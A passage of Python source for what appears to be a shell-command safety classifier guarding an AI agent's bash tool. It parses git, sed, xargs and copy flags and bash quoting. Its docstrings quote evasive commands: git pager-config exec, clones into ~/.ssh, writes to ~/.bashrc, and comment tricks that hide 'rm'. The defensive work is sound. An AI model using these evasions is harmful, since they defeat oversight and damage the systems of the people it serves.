payload command (PRD §3.2 step 5). ``-i``/``-e``/``-l`` and their long forms ``--replace``/``--eof``/
``--max-lines`` take their value ATTACHED only (``-iREPL``, ``--replace=R``), so ``xargs -i rm`` runs ``rm``
and is not in this table (CR-05 it4); the optional-value options are in :data:`XARGS_ATTACHED_FLAGS`."""

XARGS_ATTACHED_FLAGS = frozenset({"-i", "-e", "-l", "--replace", "--eof", "--max-lines"})
XARGS_BOOLEAN_FLAGS = frozenset({
    "-0", "-o", "-p", "-r", "-t", "-x", "--null", "--open-tty", "--interactive", "--no-run-if-empty",
    "--verbose", "--exit", "--show-limits", "--help", "--version",
})
"""The rest of xargs(1)'s options. A token the three tables do not know is an option this classifier does not
read, so where its operand ends is unknown: the payload is the unparsed placeholder (CR-05 it4)."""

PARALLEL_VALUE_FLAGS = frozenset({"-j", "--jobs", "-n", "--max-args", "-N", "-I", "--replace",
                                  "-L", "--max-lines", "-S", "--sshlogin", "--delay", "--timeout",
                                  "--joblog", "--results", "--tmpdir", "--colsep", "-d",
                                  "--delimiter", "-a", "--arg-file", "--retries", "--workdir", "--wd",
                                  "--tagstring", "--load", "--halt", "--nice", "--sshloginfile", "--slf",
                                  "--basefile", "--bf", "--return", "--block", "--block-size", "--recstart",
                                  "--recend", "--memfree", "--memsuspend", "--env", "--trc", "--max-replace-args"})
"""GNU ``parallel`` options that consume the next argument (parallel(1)), same role as
:data:`XARGS_VALUE_FLAGS`."""

PAYLOAD_VALUE_FLAGS: dict[str, frozenset[str]] = {
    "xargs": XARGS_VALUE_FLAGS,
    "parallel": PARALLEL_VALUE_FLAGS,
}
"""Per-runner option tables for :func:`_command_payload`. A runner with no entry is read as
"options are booleans", which is the safe reading: at worst the payload starts one token late and
the segment stays unfamiliar rather than silently read-only."""

PAYLOAD_ARGUMENT_SEPARATORS = (":::", "::::")
"""GNU ``parallel`` separates the command from its ARGUMENTS with these (``parallel rm -rf {} :::
a b``). Everything after one is data for the command, not more command (parallel(1))."""

GIT_PUSH_SIGNATURE = "git push"
GIT_PUSH_DELETE_SIGNATURE = "git push --delete"
GIT_REFSPEC_DELETE_PREFIX = ":"
"""``git push origin :branch`` deletes the remote branch — git's older spelling of
``git push --delete origin branch``, and the one muscle memory still reaches for
(git-push(1): "pushing an empty source deletes the ref").

Without this the colon form signed as a plain, non-destructive ``git push``: the two commands do
exactly the same irreversible thing and only one of them was classified. Canonicalizing it onto
the ``--delete`` signature means both spellings are one entry in every set that names it — the
``auto`` blacklist, the ungrantable destructive defaults, and any grant key."""

GIT_CONFIG_SIGNATURE = "git config"
"""The plain ``git config`` key. A write that is not one of
``GateSettings.git_config_dangerous_keys`` keeps it (grantable); a dangerous one gets its key
appended and goes destructive; a read keeps it and is read-only."""

GIT_INLINE_CONFIG_FLAG = "-c"
GIT_INLINE_CONFIG_ENV_FLAG = "--config-env"
"""``git -c key=value CMD`` and ``git --config-env=key=VAR CMD`` set a config key for ONE command,
on any subcommand — ``git -c core.pager='sh -c evil' log`` turns a read into an exec. Both forms
are scanned on every ``git`` segment and a dangerous key is lifted into its own destructive
segment, so the host command keeps its own signature and the config write is still seen."""

GIT_CONFIG_READ_FLAGS = frozenset({
    "--get", "--get-all", "--get-regexp", "--get-urlmatch", "--get-color", "--get-colorbool",
    "-l", "--list",
})
GIT_CONFIG_WRITE_FLAGS = frozenset({
    "--add", "--unset", "--unset-all", "--replace-all", "--remove-section", "--rename-section",
    "--edit", "-e",
})
GIT_CONFIG_VALUE_FLAGS = frozenset({"--file", "-f", "--blob", "--type", "-t", "--default"})
"""git-config(1)'s three flag families: the ones that read, the ones that write, and the ones
whose next token is a value rather than the key. ``--global``/``--system``/``--local``/
``--worktree`` choose a FILE, not a direction, so they say nothing here — a scope flag with a key
and a value is still a write, which is why the direction is decided by flags and positionals
together."""

GIT_CONFIG_READ_SUBCOMMANDS = frozenset({"get", "list", "get-all", "get-regexp", "get-urlmatch"})
GIT_CONFIG_WRITE_SUBCOMMANDS = frozenset({
    "set", "unset", "add", "replace-all", "remove-section", "rename-section", "edit",
})
"""git 2.46's subcommand spelling (``git config set core.pager x``) alongside the classic flag
form. Without these, the modern spelling of exactly the same write would read as a bare key."""

SED_IN_PLACE_SPELLINGS: tuple[str, ...] = (
    "-i", *(f"--{'in-place'[:length]}" for length in range(1, len("in-place") + 1))
)
"""``-i`` and every GNU getopt prefix of ``--in-place`` (``--i`` … ``--in-place``): ``in-place`` is the
only sed long option starting with ``i``, so ``sed -n --in-pl d f`` empties ``f`` like ``sed -i``."""

SED_MODE_FLAGS: tuple[tuple[str, tuple[str, ...]], ...] = (
    ("-i", SED_IN_PLACE_SPELLINGS),
    ("-n", ("-n", "--quiet", "--silent")),
)
"""``sed``'s mode is its flag: ``sed -n`` is the read-only signature listed in
``READ_ONLY_SIGNATURES_DEFAULT``, ``sed -i`` edits its file arguments in place. First match
wins, so ``sed -n -i`` is a write (PRD §3.2 steps 7-8)."""

CURRENT_DIRECTORY = "."
"""Where a destination-less ``git init`` puts the repository it creates (git-init(1))."""

GIT_CLONE_VALUE_FLAGS = frozenset({
    "-o", "--origin", "-b", "--branch", "-u", "--upload-pack", "--reference",
    "--reference-if-able", "--depth", "--separate-git-dir", "-c", "--config", "-j", "--jobs",
    "--template", "--shallow-since", "--shallow-exclude", "--filter", "--server-option",
    "--bundle-uri",
})
GIT_INIT_VALUE_FLAGS = frozenset({
    "--template", "--separate-git-dir", "-b", "--initial-branch", "--object-format", "--ref-format",
})
GIT_WORKTREE_ADD_VALUE_FLAGS = frozenset({"-b", "-B", "--reason"})
GIT_SUBMODULE_ADD_VALUE_FLAGS = frozenset({"-b", "--branch", "--name", "--reference", "--depth"})
"""Options of the four git subcommands that create something on disk, whose next token is a
VALUE and not the destination. Without them ``git clone -b main URL`` would report a write to
``main`` (git-clone(1), git-init(1), git-worktree(1), git-submodule(1))."""

GIT_DESTINATION_FIRST = "first"
GIT_DESTINATION_FIRST_OR_CWD = "first-or-cwd"
GIT_DESTINATION_LAST_OR_URL = "last-or-url"
"""How a git subcommand names the directory it creates: the first positional, the first with the
current directory as the default, or the last of two — falling back to the repository name inside
the URL when only the source is given."""

GIT_DESTINATION_SHAPES: dict[str, tuple[frozenset[str], str]] = {
    "git clone": (GIT_CLONE_VALUE_FLAGS, GIT_DESTINATION_LAST_OR_URL),
    "git init": (GIT_INIT_VALUE_FLAGS, GIT_DESTINATION_FIRST_OR_CWD),
    "git worktree add": (GIT_WORKTREE_ADD_VALUE_FLAGS, GIT_DESTINATION_FIRST),
    "git submodule add": (GIT_SUBMODULE_ADD_VALUE_FLAGS, GIT_DESTINATION_LAST_OR_URL),
}
"""PRD §3.2 step 8 for git: the four subcommands whose argument names a DIRECTORY THEY CREATE.

``git clone https://x ~/.ssh`` writes a whole repository into ``~/.ssh`` — including a
``.git/hooks`` directory whose contents git will later execute — and reported no write target at
all, so the protected-path tier never saw it (v0.14 critic A3). Same for ``git init ~/.ssh``,
``git worktree add DEST`` and ``git submodule add URL DEST``.

Per-subcommand because git spells the destination four different ways; the shapes are named above
rather than written as three branches, and the value-flag tables keep an option's argument from
being read as the destination."""

GIT_NO_INDEX_SUBCOMMAND = "diff"
GIT_OUTPUT_FLAG = "--output"
GIT_NO_INDEX_FLAG = "--no-index"
"""The two git spellings that make a read-only-looking command touch the filesystem (Phase 10,
D-20, D-51). ``git --output=F`` (or ``--output F``) WRITES F for EVERY subcommand (CR-09 / CR-53 it4:
``stash list|show``, ``reflog``, ``shortlog``, ``whatchanged``, ``diff-tree`` and the rest all take
log or diff options, so the scan keys on the flag, not on a table of subcommands), and ``git diff
--no-index A B`` compares two arbitrary paths outside any repository. Exact spellings are
complete: git rejects an abbreviation of either (git-diff(1); RESEARCH row j). Without them
``git diff --output=~/.bashrc`` was a plain read in every mode."""

COPY_COMMANDS = ("cp", "mv", "install", "rsync")
"""PRD §3.2 step 8: the commands whose destination is a positional argument."""

TARGET_DIRECTORY_COMMANDS = frozenset({"cp", "mv", "install", "ln"})
"""The coreutils copies (and ``ln``) that also accept the destination as a FLAG: ``-t DIR`` /
``--target-directory=DIR`` puts every positional on the SOURCE side, so reading the last
positional reported the source as the target — ``cp -t ~/.ssh mykey`` looked like a write to
``mykey`` (finding R6), and ``ln -sf -t ~/.ssh key`` still did. ``rsync`` is deliberately absent:
its ``-t`` is ``--times`` (cp(1), mv(1), install(1), ln(1), rsync(1))."""

COPY_VALUE_LETTERS = "tSmog"
"""The short options of cp/mv/install/ln whose argument follows (``-m 755``) or is attached
(``-m755``), also inside a cluster (``-sft DIR``): ``t`` is the target directory."""

TAR_FAMILY: frozenset[str] = frozenset({"tar", "bsdtar", "gtar"})
"""tar under the names it is installed as: each is read as ``tar`` (``-C DIR`` is where an
extract writes), and the ``write_shaped_commands`` setting names the family as ``tar``."""

TARGET_DIRECTORY_FLAGS = ("-t", "--target-directory")
NO_TARGET_DIRECTORY_FLAGS = ("-T", "--no-target-directory")
"""``-T`` says the destination is a plain file even when it is a directory, so the last
positional is the target — the same answer as the default path, kept explicit so the two flags
cannot be confused for each other."""

COPY_VALUE_FLAGS = frozenset({
    "-t", "--target-directory", "-S", "--suffix", "--backup",
    "-m", "--mode", "-o", "--owner", "-g", "--group", "-Z", "--context",
})
"""``cp``/``mv``/``install`` options whose next token is a VALUE, not a path. Without them
``install -m 755 -t DIR a`` would read the mode as a source and report ``DIR/755``."""

SED_SCRIPT_FLAGS = frozenset({"-e", "--expression", "-f", "--file"})
"""When present, every positional argument of ``sed`` is a file; otherwise the first
positional is the script and the rest are files."""

SED_ATTACHED_VALUE_LETTERS = "efl"
"""sed's short options whose argument may be written ATTACHED (``-e's/a/b/``, ``-f script``,
``-l 70``). Inside a cluster, everything after one of these letters is that argument, so
``sed -e's/i/x/'`` is not read as an in-place edit (sed(1))."""

SED_FLAG_LETTERS = "nsErzub"
"""sed's short options that take no value and change nothing this scanner cares about (``-n``
quiet, ``-s`` separate, ``-E``/``-r`` extended regexes, ``-z`` NUL lines, ``-u`` unbuffered, ``-b``
binary). ``e``, ``f``, ``l`` and ``i`` are handled in :func:`_sed_script_facts` because they take a
value (sed(1), D-54)."""

SED_LONG_OPTIONS = (
    "expression", "file", "in-place", "line-length", "null-data", "zero-terminated", "quiet",
    "silent", "regexp-extended", "separate", "sandbox", "debug", "posix", "unbuffered",
    "follow-symlinks", "help", "version", "binary",
)
"""sed's long options. GNU getopt accepts an exact name or a unique prefix; an unknown or ambiguous
spelling is read as running a command, the safe direction (sed(1), D-54)."""

SED_ADDRESS_FLAGS = "IM"
SED_SUBSTITUTE_PLAIN_FLAGS = "gpiImM0123456789"
SED_NO_ARGUMENT_COMMANDS = "=dDgGhHnNpPxzF"
SED_NUMBER_COMMANDS = "qQlL"
SED_TEXT_COMMANDS = "aic"
SED_FILE_COMMANDS = "rR"
SED_LABEL_COMMANDS = "btT:v"
"""The sed script grammar the scanner needs: the flags of an address (``/re/I``) and of ``s``
(``w`` and ``e`` are handled apart), and the command letters by how they take their argument
(sed(1) "Commands"; D-54)."""



INSTRUCTION_FILE_READERS: frozenset[str] = frozenset({
    "cat", "head", "tail", "wc", "grep", "ls", "stat", "sed -n", "rg", "diff", "find",
    "git show", "git log", "git diff", "git status", "git blame", "git ls-files",
    "git add", "git commit", "git grep", "echo", "printf", "test", "[",
})
"""Signatures that only READ a project instructions file when they name one (Phase 11, D-35, D-73).

A closed list: suppression of the naming mark is fail-open, so a verb joins only after its exec and
pager flags are enumerated (D-07). ``git grep -O…``, ``rg --pre``, ``sed e`` and the like are not
excluded here by flag; the classifier sets ``inline_interpreter`` on them (Phase 10) and the
predicate reads that fact. ``awk``, ``tee``, ``mv``, ``cp``, ``xargs``, ``[[`` and ``sudo`` stay off
(D-86): their false positives are accepted, since a false mark clears at turn end while the digest
holds."""

INSTRUCTION_PIPELINE_READERS: frozenset[str] = frozenset({"sort", "uniq", "cut", "tr"})
"""Signatures that read only inside a pipeline (Phase 11, D-07, D-73): ``sort -o F`` and a second
``uniq`` operand are write targets the predicate already refuses, so no operand count lives here."""


# --------------------------------------------------------------------------- public API

def classify_shell(command: str, settings: GateSettings) -> ShellClassification:
    """Classify one shell command string. PRD §3.2 steps 1-8, in order.

    Pure apart from one input: a bare relative ``cd NAME`` is read against the harness process's own ``CDPATH``
    (:func:`_apply_cd`, CR-54 it4), so the classification of ``cd sub && …`` can differ between a test and a session
    that set it. A caller that caches a classification by (command, settings) must key on that variable too (IN-53 it5).
    """
    segments, dropped = _classify_command_text(command, settings)
    return ShellClassification(segments=tuple(segments), dropped=tuple(dropped))


def _instruction_leaf(path: str) -> str:
    """The last component of ``path`` (split on ``/`` and ``\\``), casefolded."""
    return re.split(r"[/\\]", path)[-1].casefold()


def instruction_file_reads_only(
    command: str, basenames: Iterable[str], settings: GateSettings | None = None
) -> bool:
    """True when ``command`` cannot write a project instructions file (Phase 11, D-35, D-73).

    The loop's naming rule calls this for a ``bash_exec`` command that names one of ``basenames``;
    ``False`` means "mark it". The whole command is the unit: segments carry no pipeline
    membership, so every segment must pass, not just the ones that name a file.

    Reads only facts :func:`_make_segment` already set: ``signature``, ``argv``, ``write_targets``,
    ``inline_interpreter``, ``destructive``, ``unresolvable_write``, ``env_redirect`` and, for
    ``find`` alone, ``read_only`` (False once an ``-exec`` payload was lifted). It never re-parses
    flags and never reads the filesystem. Every unclear case fails toward marking: a name in the
    text but in no segment's argv or write target (``$f``, a dropped assignment, a quote-split
    target, a heredoc body), an unparsed command, an unlisted verb.
    """
    names = {str(n).casefold() for n in basenames}
    segs = classify_shell(command, settings or GateSettings()).segments
    tokens = [t.casefold() for s in segs for t in (*s.argv, *s.write_targets)]
    text = command.casefold()
    in_text = {n for n in names if n in text}
    in_segments = {n for n in names if any(n in t for t in tokens)}
    if not (in_text or in_segments):
        return True
    if in_text - in_segments:
        return False
    for s in segs:
        if s.env_redirect or s.inline_interpreter or s.destructive or s.unresolvable_write:
            return False
        if any(_instruction_leaf(t) in names for t in s.write_targets):
            return False
        sig = s.signature
        if sig in INSTRUCTION_FILE_READERS:
            if sig == "find" and not s.read_only:
                return False
        elif sig in INSTRUCTION_PIPELINE_READERS and len(segs) > 1:
            continue
        else:
            return False
    return True


COMMENT_WORD_STARTS = frozenset(";&|(")
"""Besides a blank (space, tab, newline — bash's own, never ``str.isspace()``) these are the characters
after which a ``#`` opens a comment (CR-01 / CR-02 / CR-51). ``)`` is NOT one: it closes ``$(…)``,
``<(…)`` and ``x=(…)``, where the word goes on, and the classifier does not tell that from a bare
group. ``<`` and ``>`` are not either. A ``#`` that is judged not to start a comment is only ever
over-read as text, which fails toward asking; a ``#`` wrongly judged to start one hides the rest of
the line. ``$#``, ``${#x}``, ``a#b`` and ``16#ff`` are not comments."""

BASH_BLANKS = " \t\n"

COMMENT_HAZARD_CHARS = ";&|`"
COMMENT_HAZARD_DELICATE_CHARS = "<>"
COMMENT_HAZARD_OPENERS = ("$(", "<(", ">(")
COMMENT_HAZARD_WORD_START = "-"
EXTGLOB_OPENERS = ("@(", "+(", "!(", "*(", "?(")
DELICATE_CONSTRUCT_OPENERS = ("[[", "((", *EXTGLOB_OPENERS)
"""WR-52 (it4): ``<``, ``>`` and a word starting with ``-`` count only in a text that holds a construct where
the stripper and bash can disagree about a ``#`` (:func:`_has_delicate_construct`: ``[[``, ``((`` or an extglob
opener). Elsewhere a ``#`` at the start of a word IS a comment in bash too, so ``# Step 1 -> Step 2`` and
``ls # a > b`` hide nothing and must not be read a second time as a redirection.

A dropped comment holding one of these could be hiding a command if the stripper judged a ``#`` a
comment where bash did not (``[[ a =~ (a|#b) ]]; rm x``, ``shopt -s extglob`` then ``@(a|#b)``,
``+(#) >(rm x)``). ``<`` and ``>`` are there because bash still runs a redirection after such a ``#``
(``[[ a =~ (a|#b) ]] > ~/.bashrc``), and a word starting with ``-`` because it can be the carrier's own
flag (``git log @(a|#b) --output ~/.bashrc``) (UF-1). The command is then classified a second time with
comments left in, and the dangerous segments of that reading are added
(:func:`_classify_command_text`). A comment without them has nothing to hide."""

_JOIN_TOP, _JOIN_PAREN, _JOIN_ARITH, _JOIN_BACKTICK, _JOIN_PARAM, _JOIN_FUNSUB, _JOIN_BRACKET = range(7)
"""The contexts :class:`_JoinScan` tells apart: the command text itself; a ``$(…)`` / ``<(…)`` / ``>(…)``
body; a ``$((…))`` body; a backtick body; a ``${…}`` parameter expansion; a bash 5.3 ``${ cmd; }`` /
``${| cmd; }`` body; a deprecated ``$[…]`` arithmetic body. Each is a fresh shell context with its own
quote, comment, continuation and heredoc state."""

_JOIN_CLOSERS = {
    _JOIN_PAREN: ")", _JOIN_ARITH: ")", _JOIN_BACKTICK: "`", _JOIN_PARAM: "}", _JOIN_FUNSUB: "}",
    _JOIN_BRACKET: "]",
}


ANSI_C_ESCAPES = {
    "a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r",
    "t": "\t", "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?",
}
"""The one-character escapes of a bash ``$'…'`` string (bash(1) "QUOTING")."""

ANSI_C_NUMERIC_ESCAPES = {"x": 2, "u": 4, "U": 8}
"""``\\xHH``, ``\\uHHHH`` and ``\\UHHHHHHHH``: the most hexadecimal digits each reads. ``\\NNN`` reads up
to three octal digits."""

HEX_DIGITS = "0123456789abcdefABCDEF"
OCTAL_DIGITS = "01234567"


def _decode_ansi_c(text: str, index: int) -> tuple[str, int, bool]:
    """Decode the body of a ``$'…'`` string that starts at ``index`` (just after the ``$'``).

    Returns (the string the shell would pass, the index after the closing quote, whether it closed).
    A backslash escapes the next character, so ``\\'`` does not end the string (CR-54 / WR-01). An escape
    bash does not know stays as written, and a NUL is dropped.
    """
    chars: list[str] = []
    size = len(text)
    while index < size:
        char = text[index]
        if char == "'":
            return "".join(chars), index + 1, True
        if char != "\\" or index + 1 >= size:
            chars.append(char)
            index += 1
            continue
        escape = text[index + 1]
        if escape in ANSI_C_ESCAPES:
            chars.append(ANSI_C_ESCAPES[escape])
            index += 2
            continue
        octal = escape in OCTAL_DIGITS
        if octal or escape in ANSI_C_NUMERIC_ESCAPES:
            start = index + (1 if octal else 2)
            digits, width = (OCTAL_DIGITS, 3) if octal else (HEX_DIGITS, ANSI_C_NUMERIC_ESCAPES[escape])
            end = start
            while end < size and end - start < width and text[end] in digits:
                end += 1
            if end > start:
                try:
                    code = chr(int(text[start:end], 8 if octal else 16) & (0xFF if octal else 0x1FFFFF))
                except ValueError:
                    code = text[index:end]
                chars.append("" if code == "\x00" else code)
                index = end
                continue
        if escape == "c" and index + 2 < size:
            chars.append(chr(ord(text[index + 2]) & 0x1F))
            index += 3
            continue
        chars.append(text[index : index + 2])
        index += 2
    return "".join(chars), index, False


def _ansi_c_as_single_quoted(text: str, index: int) -> tuple[str, int, bool]:
    """``$'…'`` at ``index`` (the ``$``) as the plain single-quoted word every later scanner reads."""
    decoded, end, closed = _decode_ansi_c(text, index + 2)
    quoted = "'" + decoded.replace("'", "'\\''") + ("'" if closed else "")
    return quoted, end, closed


CASE_COMMAND_WORDS = frozenset({
    "if", "then", "elif", "else", "while", "until", "do", "!", "{", "time", "coproc",
})
"""Words after which a command (so a ``case``) may still start."""


class _CaseTracker:
    """Which unquoted ``)`` ends the pattern of a ``case`` clause rather than a ``$(`` or a group.

    ``$(case x in a) rm y;; esac)`` holds a ``)`` that closes nothing: the pattern's terminator. A
    scanner that counts parentheses closes the substitution there and reads the clause body as part
    of the outer command (B WR-55). The tracker follows words at command position: ``case`` opens one
    (remembering the parenthesis depth), ``esac`` closes it, and a ``)`` at that depth while one is
    open is a pattern terminator. A ``case`` that is an argument (``git log --grep case``) is not at
    command position and opens nothing.
    """

    __slots__ = ("starts", "word", "command", "stray")

    def __init__(self) -> None:
        self.starts: list[int] = []
        self.word = ""
        self.command = True
        self.stray = False  # an `esac` met with no `case` of this scan open: the end of an enclosing clause

    def opaque(self) -> None:
        """A quote, an escape or a substitution is part of the current word: it is no keyword."""
        self.word = "\0"

    def step(self, char: str, depth: int) -> None:
        """Feed one unquoted character; ``depth`` is the parenthesis depth it stands at."""
        if char in " \t\n;&|()<>":
            word, self.word = self.word, ""
            if word:
                if self.command and word == "case":
                    self.starts.append(depth)
                    self.command = False
                elif self.command and word == "esac":
                    if self.starts:
                        self.starts.pop()
                    else:
                        self.stray = True
                    self.command = False
                elif not (self.command and word in CASE_COMMAND_WORDS):
                    self.command = False
            if char in "\n;&|(":
                self.command = True
            elif char == ")":
                self.command = False
        else:
            self.word += char

    def at_pattern_end(self, depth: int) -> bool:
        """Is a ``)`` at this depth the end of a ``case`` pattern (call after :meth:`step`)?"""
        return bool(self.starts) and self.starts[-1] == depth

    def pattern_end(self) -> None:
        self.command = True


def _is_arithmetic(text: str, first: int) -> bool:
    """Is the ``((`` whose first ``(`` is at ``first`` arithmetic (CR-54, CR-03)?

    Bash reads ``((…))`` (and ``$((…))``) as arithmetic only when the inner ``(`` closes right before
    the outer one: ``$((1+2))`` is a number, ``$((ls); rm x)`` is a command substitution that starts
    with a subshell and ``$((1+2)*3)`` falls back to one too. Anything that does not balance is not
    arithmetic, so the unbalanced-text ask applies to it."""
    outer = _matching(text, first)
    if outer >= len(text):
        return False
    return _matching(text, first + 1) + 1 == outer


HEREDOC_KINDS = (_JOIN_TOP, _JOIN_PAREN, _JOIN_BACKTICK, _JOIN_FUNSUB)
"""The contexts in which a ``<<`` is a heredoc operator. In arithmetic, ``$[…]`` and ``${…}`` it is a
shift or text (CR-03)."""

IDENTIFIER_CHARS = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789_"
"""What may stand right before the ``[`` of an array subscript, ``a[1<<1]=3``: inside it ``<<`` shifts."""


def _read_heredoc_delimiter(
    text: str, index: int, closer: str = ""
) -> tuple[str, bool, int, bool]:
    """Read the word after ``<<`` / ``<<-``: (the delimiter, whether any of it was quoted, the end, ok).

    The delimiter is the word with its quoting removed, as bash does: ``'E'``, ``"E"``, ``\\E``,
    ``$'E'`` (decoded, ``$'E\\x46'`` is ``EF``) and ``$"E"`` all give ``E``; any quoting at all makes
    the body literal data (``quoted``). A backslash-newline inside the word is a continuation and
    joins the lines first. The word ends at a blank, an operator (:data:`HEREDOC_WORD_STOPS`) or the
    ``closer`` of the context it is read in (the backtick of a backtick body), but a newline inside
    quotes belongs to it. ``ok`` is False when a quote never closes."""
    chars: list[str] = []
    quoted = False
    size = len(text)
    while index < size:
        char = text[index]
        if char in " \t\n" or char in HEREDOC_WORD_STOPS or (closer and char == closer):
            break
        if char == "\\":
            if text[index + 1 : index + 2] == "\n":
                index += 2
                continue
            quoted = True
            chars.append(text[index + 1 : index + 2])
            index += 2
            continue
        if char == "$" and text[index + 1 : index + 2] == "'":
            decoded, index, closed = _decode_ansi_c(text, index + 2)
            quoted = True
            chars.append(decoded)
            if not closed:
                return "".join(chars), quoted, index, False
            continue
        if char == "$" and text[index + 1 : index + 2] == '"':
            index += 1
            continue
        if char == "`" or (char == "$" and text[index + 1 : index + 2] in ("(", "{")):
            # A substitution inside the delimiter word is part of the word and is never run:
            # `<<E$(cat <<F` has the delimiter `E$(cat <<F` and everything up to the `)` in it.
            end = _skip_word_part(text, index)
            if end > size:  # it never closes
                return "".join(chars), quoted, size, False
            chars.append(text[index:end])
            index = end
            continue
        if char == "'":
            end = text.find("'", index + 1)
            if end == -1:
                return "".join(chars), True, size, False
            quoted = True
            chars.append(text[index + 1 : end])
            index = end + 1
            continue
        if char == '"':
            index += 1
            quoted = True
            while index < size and text[index] != '"':
                if text[index] == "\\" and text[index + 1 : index + 2] in ('$', '`', '"', "\\", "\n"):
                    if text[index + 1] != "\n":
                        chars.append(text[index + 1])
                    index += 2
                    continue
                chars.append(text[index])
                index += 1
            if index >= size:
                return "".join(chars), True, size, False
            index += 1
            continue
        chars.append(char)
        index += 1
    return "".join(chars), quoted, index, True


ARRAY_ASSIGNMENT_WORD_RE = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*\+?=$")
"""The word in front of the ``(`` of an array literal: ``x=``, ``x+=`` (``declare -a x=(…)`` has it as its operand)."""


def _current_word(out: list[str]) -> str:
    """The word being built at the end of ``out``: the text after the last blank or operator (bounded)."""
    chars: list[str] = []
    for piece in reversed(out):
        for char in reversed(piece):
            if char in BASH_BLANKS or char in COMMENT_WORD_STARTS:
                return "".join(reversed(chars))
            chars.append(char)
        if len(chars) > 256:
            break
    return "".join(reversed(chars))


def _array_literal_is_plain(text: str, open_index: int) -> bool:
    """Is the ``(`` at ``open_index`` the start of an array literal bash reads as plain words (CR-01 / CR-55 it4)?

    Words, quotes and substitutions (stepped over whole) up to a ``)`` are a literal. An unquoted ``;``, ``&``,
    ``|``, ``<``, ``>`` or ``(``, a ``#`` that starts a word, or no closing ``)`` at all is a syntax error in
    bash, which then runs the lines after it; this says so by returning False."""
    size = len(text)
    index = open_index + 1
    word_start = True
    while index < size:
        char = text[index]
        if char == ")":
            return True
        if char == "#" and word_start:
            # bash allows a comment between the elements of a multi-line literal; it runs to the newline
            newline = text.find("\n", index)
            if newline < 0:
                return False
            index = newline
            continue
        if char in ";&|<>(":
            return False
        if char == "$" and text[index + 1 : index + 2] == "'":
            _, index, closed = _decode_ansi_c(text, index + 2)
            if not closed:
                return False
            word_start = False
            continue
        if char == "$" and text[index + 1 : index + 2] == '"':
            index += 1
            continue
        step = _skip_word_part(text, index)
        if step > size:
            return False
        word_start = char in BASH_BLANKS
        index = step
    return False


def _collapse_array_literals(text: str) -> str:
    """Replace every ``NAME=( … )`` / ``NAME+=( … )`` by ``NAME=(__lh_array__)``: one blank-free word.

    ``shlex`` splits ``x=(a b)`` at the blank, so its second half (``b)``) was read as the command and the real
    command after the assignment was never looked at (CR-01 it4). The elements are words: their substitutions
    were lifted before this, and nothing else in them runs."""
    out: list[str] = []
    index = 0
    size = len(text)
    while index < size:
        char = text[index]
        step = _skip_word_part(text, index) if char in "\\'\"`$" else index + 1
        if step > index + 1 or char in "\\'\"`":
            step = min(step, size)
            out.append(text[index:step])
            index = step
            continue
        if char == "(" and out and out[-1][-1:] == "=" and ARRAY_ASSIGNMENT_WORD_RE.match(_current_word(out)):
            end = _matching(text, index)
            if end < size:
                out.append(ARRAY_PLACEHOLDER)
                index = end + 1
                continue
        out.append(char)
        index += 1
    return "".join(out)


ARRAY_PLACEHOLDER = "(__lh_array__)"


class _JoinScan:
    """One recursive pass over the command text: continuations dropped, comments stripped, heredoc
    bodies removed.

    ``balanced`` ends False when a quote, a backtick, a ``$(``, a ``${`` is still open at the end of its
    context, or when the scan met a layout it cannot read with certainty (a heredoc whose line carries
    a newline inside a nested ``$(``). Bash refuses the first and the classifier cannot trust its own
    reading of either, and :func:`_join_continuations` says so (CR-54 / WR-01).

    Heredocs are read here, in the one pass that already follows quotes, continuations, comments and
    nested contexts, not by a pass of their own over physical lines (CR-01 / CR-52): an operator seen
    inside a quote, a comment, arithmetic or a subscript is text; one seen anywhere else queues its
    delimiter, and the body starts after the next real newline of the SAME context, so a heredoc inside
    ``"$(cat <<'EOF' … EOF )"`` or a lifted payload is stripped before its text is read as quoting
    (WR-01 / WR-51).
    """

    def __init__(self, text: str, strip_comments: bool = True, delicate: bool | None = None) -> None:
        self.text = text
        self.index = 0
        self.balanced = True
        self.strip_comments = strip_comments
        self.delicate = _has_delicate_construct(text) if delicate is None else delicate
        self.hazard = False  # a comment that could hold a command was dropped; see COMMENT_HAZARD_CHARS

    def scan(self, kind: int, single: str = "quote") -> tuple[str, bool]:
        """Scan one context from ``self.index``; returns (its text, whether its closer was met).

        The closer itself is consumed but not included. Comments are recognised in the command text and
        in ``$(…)``, backtick and funsub bodies only: never in a parameter expansion or arithmetic,
        where ``#`` is an operator.

        ``single`` is how a ``'`` is read in a ``${…}`` that stands inside double quotes (CR-01 it5):
        ``"quote"`` opens a quote (everywhere else), ``"literal"`` is an ordinary character (the WORD of
        ``"${x:-WORD}"``), ``"unsure"`` is a pattern operator whose reading depends on the bash version,
        so a ``'`` there makes the text unreadable.
        """
        text, size = self.text, len(self.text)
        out: list[str] = []
        quote = ""
        word_start = True  # judged on the JOINED text: `a\\` newline `#b` is the word `a#b`
        nested = 0  # `(` open inside a $( body, `[` inside a $[ body, or `{` open inside a funsub body
        groups = 0  # bare `( … )` groups open in this context: the `)` that closes one ends a word
        bracket = 0  # `name[` subscripts open on this line: `<<` inside is a shift
        pending: list[list] = []  # heredocs whose body starts at the next newline: [delimiter, dash, expand, slot]
        tracker = _CaseTracker()  # a `)` that ends a `case` pattern does not close a `$(` (B WR-55)
        comments = self.strip_comments and kind in (
            _JOIN_TOP, _JOIN_PAREN, _JOIN_BACKTICK, _JOIN_FUNSUB
        )
        while self.index < size:
            index = self.index
            char = text[index]
            if quote == "'":
                out.append(char)
                self.index += 1
                quote = "" if char == "'" else quote
                continue
            if char == "\\":
                if text[index + 1 : index + 2] != "\n":
                    out.append(text[index : index + 2])
                    word_start = False
                    tracker.opaque()
                self.index += 2  # backslash-newline is dropped, in double quotes too
                continue
            if char == "`":
                if quote == "" and kind == _JOIN_BACKTICK:
                    self.index += 1
                    return "".join(out), True
                out.append(char)
                self.index += 1
                self._nested(out, _JOIN_BACKTICK, bool(pending))
                word_start = False
                tracker.opaque()
                continue
            if char == "$":
                following = text[index + 1 : index + 2]
                if quote == "" and following == "'":
                    # CR-54 / WR-01: `$'it\\'s'` is one word. Decoded here into the single-quoted form
                    # every later scanner reads, so `$'rm'` signs as `rm` and `\\'` closes nothing.
                    quoted, self.index, closed = _ansi_c_as_single_quoted(text, index)
                    out.append(quoted)
                    self.balanced = self.balanced and closed
                    word_start = False
                    tracker.opaque()
                    continue
